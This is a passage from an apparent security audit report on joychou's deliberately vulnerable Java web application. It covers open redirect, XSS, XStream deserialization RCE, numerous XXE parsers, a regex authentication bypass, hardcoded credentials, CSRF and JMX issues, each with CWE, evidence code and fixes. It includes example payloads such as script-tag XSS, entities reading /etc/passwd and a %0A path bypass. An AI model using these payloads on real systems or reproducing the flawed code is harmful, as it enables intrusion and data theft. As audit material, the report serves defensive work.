- **Explanation**: `response.sendRedirect()` is called with fully attacker-controlled input and no validation, producing a 302 redirect to any URL (e.g. `/urlRedirect/sendRedirect?url=https://evil.example.com`). This enables phishing via the trusted domain and can be used to bypass URL-validation logic in downstream components that trust redirects originating from this application. The secure sibling endpoint (`/sendRedirect/sec`) demonstrates the correct fix using `SecurityUtil.checkURL`, which is absent here.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unsanitized request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the HTTP response body. Since the controller returns a `String` with `@ResponseBody` and no output encoding is applied, an attacker can craft a URL such as `/xss/reflect?xss=<script>alert(document.cookie)</script>` (or use `<img src=x onerror=...>` payloads) that executes arbitrary JavaScript in the victim's browser when the link is visited. This enables session hijacking, credential theft, and defacement, and can be delivered via phishing links or embedded in other pages.

### [HIGH] Stored XSS via attacker-controlled cookie reflected back to client
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
and
```java
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The `/xss/stored/store` endpoint writes an arbitrary attacker-supplied string into the `xss` cookie without validation or encoding (step 1, line 43). The `/xss/stored/show` endpoint then returns the cookie value unencoded in the response body (step 2, line 58). An attacker can inject a payload such as `<script>alert(document.cookie)</script>` via the store endpoint (or directly set the cookie via JavaScript/HTTP on the same domain), and any user or code path that renders `/xss/stored/show` will execute the payload. Because the payload persists in the cookie, it is a stored/persistent XSS: every request to the show endpoint by the affected browser triggers execution, allowing session hijacking and malicious actions on behalf of the victim. Additionally, the cookie is set without the `HttpOnly` or `Secure` flags, making it readable by injected JavaScript.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java`:28-29
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint takes attacker-controlled raw XML from the request body and deserializes it with XStream configured with `AnyTypePermission.ANY`, which disables all type filtering. An attacker can send a crafted XML payload (e.g., using known gadget chains such as `EventHandler`, `ProcessBuilder`, or `javax.naming` JNDI lookup gadgets depending on the classpath) to instantiate arbitrary classes and invoke methods during deserialization, resulting in unauthenticated Remote Code Execution on the server. Since the endpoint is a public `@PostMapping("/xstream")` with no authentication shown, any unauthenticated user able to reach the endpoint can achieve full server compromise. The mitigation is to remove `AnyTypePermission.ANY` and use a strict allowlist (`xstream.allowTypes(...)`) plus upgrade XStream to a patched version (≥ 1.4.11, ideally latest).

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The XML parser is created with default settings, which allow external entity resolution. An attacker sends a POST with a DTD declaring an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`), causing arbitrary local file reads, internal network SSRF via `http://` entities, or denial of service via entity expansion (billion laughs). The `/xmlReader/sec` handler in the same file shows the correct fix (disallow-doctype-decl + disable external entities), confirming the `/vuln` variant is exploitable.

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated without disabling DTDs or external entities. Attacker-controlled request body is parsed directly, enabling arbitrary file disclosure (`file://`), SSRF to internal services, and DoS via entity expansion.

### [HIGH] XML External Entity (XXE) injection in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default configuration resolves external entities from attacker-supplied XML. An attacker can read local files, perform SSRF against internal network hosts, or cause denial of service with recursive entity expansions.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is not hardened (`setFeature(...disallow-doctype-decl...)` is only done in the `/SAXParser/sec` handler). Default JAXP factories resolve external entities, so attacker-supplied XML can trigger local file read, internal SSRF, or entity-expansion DoS.

### [HIGH] XML External Entity (XXE) injection in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester wraps a SAX parser with default (unsafe) settings. External entities in the request body are resolved, allowing arbitrary file disclosure, SSRF to internal endpoints, and billion-laughs DoS.

### [HIGH] XML External Entity (XXE) injection with response reflection in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: The parser uses default settings allowing external entities, and — worse — the parsed node content is reflected back in the HTTP response. This is a non-blind, directly exploitable XXE: an attacker submits XML with an external entity referencing `file:///etc/passwd` (or an internal `http://` URL) and reads the file contents or internal service responses directly in the response body. This is the most severe variant in the file.

### [HIGH] XXE via XInclude in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude support is explicitly enabled without any parser hardening. An attacker supplies `<xi:include href="file:///etc/passwd" parse="text"/>` (or an `http://` href for SSRF) in the request body, and the parser resolves the include, reading local files or making internal network requests.

### [HIGH] XML External Entity (XXE) injection in XMLReader-via-SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from the unhardened factory resolves external entities by default. Attacker-controlled XML body enables local file read, internal SSRF, and entity-expansion denial of service.

### [HIGH] XML External Entity (XXE) injection in DocumentHelper (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses the bundled dom4j SAX parser with external entity resolution enabled (the in-code comment notes the fix requires upgrading dom4j to ≥ 2.1.1). On vulnerable dom4j versions, attacker-supplied XML with an external entity results in arbitrary file read, internal SSRF, or DoS.

### [HIGH] XXE via XMLBeam projection deserialization (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The endpoint binds the request body to an `@ProjectedPayload` XMLBeam projection. Vulnerable versions of Spring Data Commons / XMLBeam (CVE-2018-1259) parse the XML payload with a parser that does not disable external entities, allowing an attacker to read arbitrary files from the server or perform SSRF against internal services by submitting a crafted XML document with an external entity in `//userName`.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-supplied `.xlsx` file (which is a ZIP of XML documents, e.g. `[Content_Types].xml`) and parses it with Apache POI's `XSSFWorkbook`. In POI versions ≤ 3.10, the underlying XML parser is instantiated without disabling external entities and DTDs, so an attacker can embed a malicious external entity (e.g. in `[Content_Types].xml`) and upload the crafted file to `/ooxml/readxlsx`. The XML parser then resolves the entity, allowing the attacker to read arbitrary files from the server (with the file contents potentially reflected back through the parsed cell values returned by the endpoint), perform internal SSRF against the application's network, or cause a denial of service (billion laughs / entity expansion, present up to POI 3.14). The fix is to upgrade poi-ooxml to 3.15 or above, or to harden the parser by disabling DTDs and external entities.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via malicious XLSX file upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint passes a user-supplied file directly to `xlsx-streamer`'s `StreamingReader.open()`. Versions of xlsx-streamer below 2.1.0 parse the internal XML parts of the XLSX (an OOXML zip archive) with an XML parser that does not disable external entities and DTDs. An attacker crafts an XLSX containing an XML part such as `xl/workbook.xml` with a malicious DOCTYPE (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and a reference to `&xxe;`), then uploads it to `/xlsx-streamer/readxlsx`. The XML parser resolves the external entity, allowing the attacker to read arbitrary files from the server, perform SSRF against internal services via `http://` entities, and potentially cause denial of service via entity expansion (billion laughs). The file is read from the user-controlled `MultipartFile` stream with no validation, making this directly exploitable. Upgrading xlsx-streamer to 2.1.0+ (which disables external entities) or configuring a hardened XML parser mitigates the issue.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Authentication bypass via newline in regex path matcher (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863 (Incorrect Authorization)
- **Evidence**:
```
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` uses `Pattern.matches()` without `Pattern.DOTALL`, so the `.` in `/black_path.*` does not match newline characters. A request to `/black_path%0A` (URL-encoded `%0A` is decoded to `\n` before matching) fails to match the rule and falls through to `.anyRequest().authenticated()` instead of being denied. An unauthenticated attacker (or a user without admin rights) can access the blacklisted `/black_path` endpoints by appending a newline, bypassing the access-control deny rule. This is exactly the flaw behind Spring Security CVE-2022-22978, as the comment in the code itself acknowledges.

### [HIGH] Hardcoded plaintext credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The usernames and passwords for the `joychou` and `admin` accounts are hardcoded in plaintext in the source. Anyone with access to the source code or the compiled artifact (JAR strings/decompilation) obtains valid credentials, including the `ADMIN` role. The `admin` account grants privileged access to the application. Passwords should be externalized (e.g., environment variables) and stored encoded with `PasswordEncoder` (bcrypt), never in plaintext.

### [MEDIUM] CSRF protection disabled by default and trivially bypassable via configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
- **Explanation**: The custom `csrfRequestMatcher` returns `false` (no CSRF validation) whenever `csrfEnabled` is false, and `false` is the default field value. If the `joychou.security.csrf.enabled` property is missing from configuration, CSRF protection is silently turned off for the whole application, allowing an attacker to forge state-changing POST requests (e.g., password change, data modification) on behalf of an authenticated victim via a malicious page. Additionally, the check only applies to methods listed in `csrfMethod` (default `POST` only), so state-changing requests using other methods (PUT/DELETE) would never be CSRF-validated even when the feature is enabled.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configurator enabled exposes runtime control of the logging subsystem
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-489
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers a Logback `JMXConfigurator` MBean in the platform MBean server at application startup. Through this MBean, anyone who can reach the JVM's JMX connector (frequently left unauthenticated or on a weak password in production deployments) can change logger levels at runtime (hiding attacker activity from logs), and invoke configuration-reload operations. In particular, Logback's JMXConfigurator exposes reload operations that accept a URL to a remote configuration file; if JMX access is obtained, an attacker can make the application fetch and apply an attacker-controlled Logback configuration (e.g., hosted on an external server), which enables SSRF-style internal requests and, with Logback versions affected by remote-configuration issues (e.g., CVE-2021-42550-class problems), can lead to remote code execution. Because this is the *online/production* configuration, the JMX management interface should not be enabled here; remove the element or restrict JMX access with strong authentication and network controls.
